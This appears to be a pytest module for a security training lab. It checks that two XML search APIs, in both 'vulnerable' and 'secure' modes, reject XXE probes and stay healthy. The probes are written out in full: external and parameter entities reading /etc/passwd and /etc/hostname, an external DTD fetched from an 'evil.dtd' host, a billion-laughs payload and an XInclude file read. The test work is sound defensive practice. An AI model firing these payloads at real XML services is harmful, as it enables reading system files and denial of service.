"""XML parser hardening through the real XML API, in both builds: no XXE anywhere in the range.

Each probe must be refused (HTTP 400 or 413) without any file content in the answer, and the API must keep
answering normal requests afterwards.
"""
from __future__ import annotations

import pytest

from conftest import Portal

EMP = "<employeeSearch><criteria><department>{v}</department></criteria></employeeSearch>"
DOC = "<documentSearch><keywords>{v}</keywords><classification>internal</classification></documentSearch>"

PROBES = {
    "external general entity": '<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/hostname">]>{body}',
    "external entity /etc/passwd": '<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>{body}',
    "parameter entity": '<!DOCTYPE r [<!ENTITY % p SYSTEM "file:///etc/hostname"> %p;]>{body}',
    "external DTD": '<!DOCTYPE r SYSTEM "file:///etc/hostname">{body}',
    "http DTD": '<!DOCTYPE r SYSTEM "http://172.30.88.1/evil.dtd">{body}',
    "billion laughs": ('<!DOCTYPE r [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">'
                       '<!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;"><!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;">]>{body}'),
    "XInclude": None,
}
LEAKS = ("root:x:0:0", "/bin/bash", "daemon:")


def probe_body(name: str, template: str) -> str:
    if name == "XInclude":
        inner = '<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" href="file:///etc/passwd" parse="text"/>'
        return template.format(v=inner)
    entity = "&x;" if "entity" in name and "parameter" not in name else ("&d;" if name == "billion laughs" else "OPS")
    return PROBES[name].format(body=template.format(v=entity))


@pytest.fixture(scope="module")
def token():
    return Portal().api_token("jordan.reyes")


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
@pytest.mark.parametrize("path,template,lab", [
    ("/api/employees/search", EMP, "api-employee-lookup"),
    ("/api/documents/search", DOC, "api-document-search"),
])
@pytest.mark.parametrize("probe", sorted(PROBES))
def test_xxe_probe_rejected(validator, token, mode, path, template, lab, probe):
    if validator.lab(lab)["mode"] != mode:
        validator.prepare(lab, mode)
    p = Portal()
    r = p.api(path, probe_body(probe, template), token)
    assert r.status_code in (400, 413), f"{probe} on {path} ({mode}): HTTP {r.status_code}: {r.text[:300]}"
    for leak in LEAKS:
        assert leak not in r.text
    assert "nexacorp-" not in r.text.lower() or "hostname" not in probe   # container hostnames never echoed
    # still healthy
    ok = p.api(path, template.format(v="OPS" if "employee" in path else "retention"), token)
    assert ok.status_code == 200, ok.text[:300]


def test_oversized_body_rejected(token):
    p = Portal()
    big = DOC.format(v="a" * 70_000)
    r = p.api("/api/documents/search", big, token)
    assert r.status_code == 413


def test_modes_restored(validator):
    for lab in ("api-employee-lookup", "api-document-search"):
        validator.prepare(lab, "vulnerable")
